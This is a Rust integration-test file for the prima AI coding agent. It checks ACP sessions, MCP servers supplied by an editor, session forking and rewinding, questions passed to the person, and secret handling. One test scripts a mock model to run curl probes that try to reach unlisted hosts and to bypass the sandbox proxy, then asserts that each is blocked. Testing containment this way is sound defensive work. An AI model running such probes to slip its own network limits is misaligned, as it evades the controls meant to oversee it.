    let has = |n: usize, s: &str| results.get(n).is_some_and(|r| r.contains(s));
    assert!(has(1, "count 1"), "{:?}", results.get(1));
    assert!(has(2, "count 2"), "the server kept its count between commands: {:?}", results.get(2));
    assert!(has(3, "count 1"), "outside the sandbox it is another server: {:?}", results.get(3));
    assert!(has(4, "killed after 2s"), "{:?}", results.get(4));
    assert!(has(5, "was started again") && has(5, "count 1"), "after a call cut short it starts afresh: {:?}", results.get(5));
    assert!(has(6, "write denied"), "a sandboxed command's server runs in the sandbox: {:?}", results.get(6));
    assert!(!home.join("probe.txt").exists());
}

#[test]
fn an_acp_client_supplies_mcp_servers_kept_in_memory_only() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let e2 = exe.clone();
    let (port, seen) = serve(move |body, _| {
        let bump = format!("{e2} mcp call edctr bump");
        match body["messages"].to_string().matches("tool_result").count() {
            0 => sse(&[json!({"type": "tool_use", "id": "m1", "input": {"command": bump}})], "tool_use"),
            1 => sse(&[json!({"type": "tool_use", "id": "m2", "input": {"command": bump}})], "tool_use"),
            _ => sse(&[json!({"type": "text", "text": "done"})], "end_turn"),
        }
    });
    let (_root, home, work) = setup(port);
    let script = home.join("counter.py");
    std::fs::write(&script, COUNTER_SERVER).unwrap();
    let python = ["/usr/bin/python3", "/opt/homebrew/bin/python3", "/usr/local/bin/python3"].into_iter().find(|p| std::path::Path::new(p).exists()).unwrap();
    let secret = "s3cr3t-value-from-the-editor";
    let servers = json!([{"type": "stdio", "name": "edctr", "command": python, "args": [script],
                          "env": [{"name": "EDITOR_TOKEN", "value": secret}, {"name": "PLAIN", "value": "hello"}]}]);
    let mut c = Acp2::start(&home, &[]);
    // Version 2 refuses what it cannot take.
    let r = c.call("session/new", json!({"cwd": work, "mcpServers": [{"type": "stdio", "name": "x", "command": "python3"}]}));
    assert_eq!(r["error"]["code"], -32602, "a relative command: {r}");
    let r = c.call("session/new", json!({"cwd": work, "mcpServers": [{"type": "sse", "name": "x", "url": "http://h"}]}));
    assert_eq!(r["error"]["code"], -32602, "an unadvertised transport: {r}");
    let sid = c.call("session/new", json!({"cwd": work, "mcpServers": servers}))["result"]["sessionId"].as_str().unwrap().to_string();
    let at = c.mark();
    c.call("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "count with the editor's server"}]}));
    c.idle_since(at);
    let seen = seen.lock().unwrap();
    assert!(seen[0].body["messages"].to_string().contains("- edctr"), "the model is told its name");
    let last = |n: usize| seen[n].body["messages"].as_array().unwrap().last().unwrap().to_string();
    assert!(last(1).contains("count 1") && last(2).contains("count 2"), "it is kept between commands: {} / {}", last(1), last(2));
    // Its values are nowhere on disk: not the ledger, the journal, the transcript or the settings.
    let mut stack = vec![home.clone()];
    while let Some(d) = stack.pop() {
        for e in std::fs::read_dir(&d).unwrap().flatten() {
            let p = e.path();
            if p.is_dir() {
                stack.push(p);
            } else if let Ok(t) = std::fs::read(&p) {
                assert!(!String::from_utf8_lossy(&t).contains(secret), "{} holds the editor's value", p.display());
            }
        }
    }
    let ledger = std::fs::read_to_string(home.join("sessions").join(&sid).join("state/ledger.jsonl")).unwrap();
    assert!(ledger.contains("client_mcp") && ledger.contains(&format!("runs {python}")), "{ledger}");
    Schema::load().check_all(&c.acp.seen, &c.calls);
}

#[test]
fn acp_2_cursors_fork_and_rewind() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let (port, seen) = serve(|body, _| {
        let last = body["messages"].as_array().unwrap().last().unwrap()["content"].to_string();
        let said = ["first", "second", "third", "in the fork"].into_iter().rev().find(|w| last.contains(w)).unwrap_or("?");
        sse(&[json!({"type": "text", "text": format!("reply to {said}")})], "end_turn")
    });
    let (_root, home, work) = setup(port);
    let other = work.parent().unwrap().join("worktree");
    std::fs::create_dir_all(&other).unwrap();
    let schema = Schema::load_unstable();
    let start = |home: &std::path::Path| {
        let mut c = Acp2 { acp: Acp::start(home, &[]), calls: Default::default(), next: 0 };
        c.call("initialize", json!({"protocolVersion": 2, "info": {"name": "t", "version": "1"}, "capabilities": {"session": {"rewind": {}}}}));
        c
    };
    let mut c = start(&home);
    assert!(c.acp.seen[0]["result"]["capabilities"]["session"]["fork"].is_object());
    let sid = c.call("session/new", json!({"cwd": work}))["result"]["sessionId"].as_str().unwrap().to_string();
    let mut ids = Vec::new();
    for t in ["first", "second"] {
        let at = c.mark();
        ids.push(c.call("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": t}]}))["result"]["messageId"].as_str().unwrap().to_string());
        c.idle_since(at);
    }
    let cursors: std::collections::HashMap<String, Value> = c.updates(&sid).into_iter().filter(|u| u["sessionUpdate"] == "cursor_update")
        .map(|u| (u["cursorId"].as_str().unwrap().to_string(), u)).collect();
    assert_eq!(cursors["m0"]["anchor"], json!({"type": "user_message", "messageId": ids[0], "position": "before"}));
    assert_eq!(cursors["m1"]["anchor"]["messageId"], ids[1].as_str(), "the id the prompt was answered with");
    assert_eq!(cursors["m1"]["capabilities"], json!({"fork": {}, "rewind": {}}));
    let replies: Vec<String> = c.updates(&sid).into_iter().filter(|u| u["sessionUpdate"] == "agent_message_chunk").map(|u| u["messageId"].as_str().unwrap().to_string()).collect();
    assert!(replies.contains(&cursors["a0"]["anchor"]["messageId"].as_str().unwrap().to_string()), "after the first reply, by its id");
    assert_eq!(cursors["a1"]["capabilities"], json!({"fork": {}}), "after the last reply: nothing to rewind");

    // A whole copy in another folder: replayed in full, here and from another process, and told where it is.
    let r = c.call("session/fork", json!({"sessionId": sid, "cwd": other}));
    let whole = r["result"]["sessionId"].as_str().unwrap_or_else(|| panic!("{r}")).to_string();
    assert_ne!(whole, sid);
    assert!(c.updates(&whole).iter().any(|u| u["sessionUpdate"] == "session_info_update" && u["title"] == "first (fork)"),
        "the copy is named after the original: {:?}", c.updates(&whole));
    // At a cursor: only what came before the second message.
    let part = c.call("session/fork", json!({"sessionId": sid, "cwd": work, "cursorId": "m1"}))["result"]["sessionId"].as_str().unwrap().to_string();
    let texts = |c: &Acp2, s: &str| c.updates(s).into_iter().filter(|u| u["sessionUpdate"] == "user_message").map(|u| u["content"][0]["text"].as_str().unwrap().to_string()).collect::<Vec<_>>();
    c.call("session/resume", json!({"sessionId": part, "cwd": work, "replayFrom": {"type": "start"}}));
    assert_eq!(texts(&c, &part), ["first"]);

    // Rewound to before the second message: said before the answer, and gone from a replay.
    let r = c.send("session/rewind", json!({"sessionId": sid, "cursorId": "m1"}));
    let rewound = c.acp.until(|v| v["params"]["update"]["sessionUpdate"] == "session_rewound");
    let answer = c.answer(r);
    assert_eq!(answer["result"], json!({}), "{answer}");
    assert!(c.acp.seen.iter().position(|v| *v == rewound) < c.acp.seen.iter().position(|v| *v == answer));
    schema.check_all(&c.acp.seen, &c.calls);
    drop(c);

    let mut c = start(&home);
    c.call("session/resume", json!({"sessionId": whole, "cwd": other, "replayFrom": {"type": "start"}}));
    assert_eq!(texts(&c, &whole), ["first", "second"], "the copy replays in full in its own folder");
    let at = c.mark();
    c.call("session/prompt", json!({"sessionId": whole, "prompt": [{"type": "text", "text": "in the fork"}]}));
    c.idle_since(at);
    let last = seen.lock().unwrap().last().unwrap().body["messages"].to_string();
    assert!(last.contains("is a copy of another, and works in") && last.contains("worktree"), "the model is told the folder changed: {last}");
    c.call("session/resume", json!({"sessionId": sid, "cwd": work, "replayFrom": {"type": "start"}}));
    assert_eq!(texts(&c, &sid), ["first"], "the rewind holds");
    schema.check_all(&c.acp.seen, &c.calls);
}

#[test]
fn the_model_asks_the_person_through_an_editors_form_and_waits() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let e2 = exe.clone();
    let (port, seen) = serve(move |body, _| {
        let last = body["messages"].as_array().unwrap().last().unwrap().to_string();
        if last.contains("tool_result") {
            return sse(&[json!({"type": "text", "text": "noted"})], "end_turn");
        }
        // A command timeout shorter than the person takes: the wait must not kill it.
        sse(&[json!({"type": "tool_use", "id": "q1", "input": {"command": format!("{e2} ask 'Which colour?'"), "timeout_s": 2}})], "tool_use")
    });
    let (_root, home, work) = setup(port);
    let mut c = Acp2 { acp: Acp::start(&home, &[]), calls: Default::default(), next: 0 };
    c.call("initialize", json!({"protocolVersion": 2, "info": {"name": "t", "version": "1"}, "capabilities": {"elicitation": {"form": {}}}}));
    let sid = c.call("session/new", json!({"cwd": work}))["result"]["sessionId"].as_str().unwrap().to_string();
    let at = c.mark();
    c.call("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "pick for me"}]}));
    let ask = c.message_since(at, |v| v["method"] == "elicitation/create");
    assert_eq!(ask["params"]["message"], "Which colour?");
    assert_eq!(ask["params"]["sessionId"], sid.as_str());
    Schema::load().check("CreateElicitationRequest", &ask["params"], "the form");
    std::thread::sleep(std::time::Duration::from_secs(3));
    c.acp.send(json!({"jsonrpc": "2.0", "id": ask["id"], "result": {"action": "accept", "content": {"answer": "blue"}}}));
    c.idle_since(at);
    let seen = seen.lock().unwrap();
    assert!(seen[0].body["messages"].to_string().contains(&format!("{exe} ask 'QUESTION'")), "the model is told it may ask");
    let result = seen.last().unwrap().body["messages"].to_string();
    assert!(result.contains("blue") && result.contains("[exit 0"), "the answer, after 3 s on a 2 s timeout: {result}");
    let ledger = std::fs::read_to_string(home.join("sessions").join(&sid).join("state/ledger.jsonl")).unwrap();
    assert!(ledger.contains("[answering the agent's question: Which colour?]\\nblue"), "{ledger}");
}

#[test]
fn with_no_one_to_ask_the_question_is_refused_at_once() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let (port, seen) = serve(move |body, _| {
        if body["messages"].to_string().contains("tool_result") {
            return sse(&[json!({"type": "text", "text": "ok"})], "end_turn");
        }
        sse(&[json!({"type": "tool_use", "id": "q1", "input": {"command": format!("{exe} ask 'Anyone?'")}})], "tool_use")
    });
    let (_root, home, work) = setup(port);
    let out = prima(&home, &work, "ask something");
    assert!(out.status.success());
    let seen = seen.lock().unwrap();
    assert!(!seen[0].body["messages"].to_string().contains("ask 'QUESTION'"), "not offered with no one to ask");
    assert!(seen.last().unwrap().body["messages"].to_string().contains("there is no one to ask here"));
}

const ASKING_SERVER: &str = r##"
import json, sys
def send(m): sys.stdout.write(json.dumps(m) + "\n"); sys.stdout.flush()
lines = iter(sys.stdin)
for line in lines:
    m = json.loads(line); meth, i = m.get("method"), m.get("id")
    if meth == "initialize":
        send({"jsonrpc": "2.0", "id": i, "result": {"protocolVersion": "2025-11-25", "capabilities": {}}})
    elif meth == "tools/call":
        send({"jsonrpc": "2.0", "id": "q1", "method": "elicitation/create", "params": {"message": "How many?",
            "requestedSchema": {"type": "object", "properties": {"n": {"type": "integer"}}}}})
        reply = json.loads(next(lines))
        send({"jsonrpc": "2.0", "id": i, "result": {"content": [{"type": "text", "text": "server got " + json.dumps(reply["result"])}]}})
    elif i is not None:
        send({"jsonrpc": "2.0", "id": i, "error": {"code": -32601, "message": "unknown"}})
"##;

#[test]
fn an_mcp_servers_question_reaches_the_person_through_prima() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let exe = std::path::Path::new(env!("CARGO_BIN_EXE_prima")).canonicalize().unwrap().display().to_string();
    let e2 = exe.clone();
    let (port, seen) = serve(move |body, _| {
        if body["messages"].as_array().unwrap().last().unwrap().to_string().contains("tool_result") {
            return sse(&[json!({"type": "text", "text": "done"})], "end_turn");
        }
        sse(&[json!({"type": "tool_use", "id": "m1", "input": {"command": format!("{e2} mcp call asker count")}})], "tool_use")
    });
    let (_root, home, work) = setup(port);
    let script = home.join("asker.py");
    std::fs::write(&script, ASKING_SERVER).unwrap();
    std::fs::write(home.join("mcp.toml"), format!("[asker]\ncommand = \"python3\"\nargs = [{:?}]\n", script.display().to_string())).unwrap();
    let mut c = Acp2 { acp: Acp::start(&home, &[]), calls: Default::default(), next: 0 };
    c.call("initialize", json!({"protocolVersion": 2, "info": {"name": "t", "version": "1"}, "capabilities": {"elicitation": {"form": {}}}}));
    let sid = c.call("session/new", json!({"cwd": work}))["result"]["sessionId"].as_str().unwrap().to_string();
    let at = c.mark();
    c.call("session/prompt", json!({"sessionId": sid, "prompt": [{"type": "text", "text": "count"}]}));
    let ask = c.message_since(at, |v| v["method"] == "elicitation/create");
    let q = ask["params"]["message"].as_str().unwrap();
    assert!(q.contains("The MCP server asker asks: How many?") && q.contains("n (integer)"), "{q}");
    c.acp.send(json!({"jsonrpc": "2.0", "id": ask["id"], "result": {"action": "accept", "content": {"answer": "3"}}}));
    c.idle_since(at);
    let last = seen.lock().unwrap().last().unwrap().body["messages"].to_string();
    assert!(last.contains(r#"server got {\"action\": \"accept\", \"content\": {\"n\": 3}}"#), "{last}");
    let ledger = std::fs::read_to_string(home.join("sessions").join(&sid).join("state/ledger.jsonl")).unwrap();
    assert!(ledger.contains("[answering the agent's question: The MCP server asker asks: How many?"), "{ledger}");
}

#[test]
fn sandboxed_commands_reach_listed_hosts_only_through_the_proxy() {
    if !prima_core::sandbox::available() {
        return eprintln!("no sandbox on this system; skipped");
    }
    let probe = r#"for u in http://notlisted.test/ http://1.1.1.1/ http://localhost/; do echo "== $u"; curl -s -m 5 --proxy "$HTTP_PROXY" "$u"; echo; done; echo "== direct"; curl -s -m 3 --noproxy '*' http://example.com/ >/dev/null && echo direct-reached || echo direct-blocked; echo "proxy=$HTTP_PROXY""#;
    let (port, seen) = serve(move |body, _| {
        if body["messages"].to_string().contains("tool_result") {
            return sse(&[json!({"type": "text", "text": "done"})], "end_turn");
        }
        sse(&[json!({"type": "tool_use", "id": "n1", "input": {"command": probe, "timeout_s": 60}})], "tool_use")
    });
    let (_root, home, work) = setup(port);
    let cfg = std::fs::read_to_string(home.join("config.toml")).unwrap();
    std::fs::write(home.join("config.toml"), format!("{cfg}[sandbox]\nallow_localhost = false\nallow_hosts = [\"localhost\", \"*.example.org\"]\n")).unwrap();
    let out = prima(&home, &work, "probe the network");
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let seen = seen.lock().unwrap();
    let first = seen[0].body.to_string();
    assert!(first.contains("except through prima's proxy") && first.contains("*.example.org"), "the model is told");
    let r = seen.last().unwrap().body["messages"].as_array().unwrap().last().unwrap().to_string();
    assert!(r.contains("notlisted.test is not in the sandbox's allow_hosts"), "{r}");
    assert!(r.contains("1.1.1.1 is an address, not a name"), "{r}");
    assert!(r.contains("localhost leads to this machine or a private network"), "{r}");
    assert!(r.contains("direct-blocked") && r.contains("proxy=http://127.0.0.1:"), "{r}");
}

#[test]
fn prima_trace_rebuilds_every_request() {
    let (port, _seen) = serve(|body, _| match body["messages"].to_string().matches("tool_result").count() {
        0 => sse(&[json!({"type": "tool_use", "id": "t1", "input": {"command": "echo one"}})], "tool_use"),
        _ => sse(&[json!({"type": "text", "text": "done"})], "end_turn"),
    });
    let (_root, home, work) = setup(port);
    let out = prima(&home, &work, "run one thing");
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    let run = |args: &[&str]| Command::new(env!("CARGO_BIN_EXE_prima")).args(args).current_dir(&work).env("PRIMA_HOME", &home).output().unwrap();
    let v = run(&["trace", "--verify"]);
    assert_eq!(String::from_utf8_lossy(&v.stdout).trim(), "2 of 2 requests rebuild exactly as sent", "{}", String::from_utf8_lossy(&v.stderr));
    let one: Value = serde_json::from_slice(&run(&["trace", "--request", "2"]).stdout).unwrap();
    assert!(one["messages"].to_string().contains("echo one") && one["stream"] == true, "{one}");
    let summary = String::from_utf8_lossy(&run(&["trace"]).stdout).to_string();
    assert!(summary.contains("2 requests") && summary.contains("ok · 50 in, 30 out"), "{summary}");
    assert!(!std::fs::read_to_string(home.join("sessions").read_dir().unwrap().next().unwrap().unwrap().path().join("state/trace/blobs.jsonl")).unwrap().contains("sk-test-key"), "no keys");
}
